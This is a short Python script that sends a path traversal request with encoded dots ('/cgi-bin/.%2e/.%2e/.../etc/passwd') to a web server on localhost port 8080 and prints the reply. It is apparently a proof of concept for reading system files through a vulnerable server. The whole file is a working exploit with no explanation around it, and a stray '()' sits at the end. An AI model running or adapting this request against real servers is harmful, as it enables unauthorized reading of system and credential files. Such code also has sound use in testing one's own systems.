import http.client


connection = http.client.HTTPConnection("localhost", 8080)
url = "/cgi-bin/.%2e/.%2e/.%2e/.%2e/etc/passwd"

connection.request("GET", url)
response = connection.getresponse()

print(response.status, response.reason)
print(response.read().decode())
connection.close()
()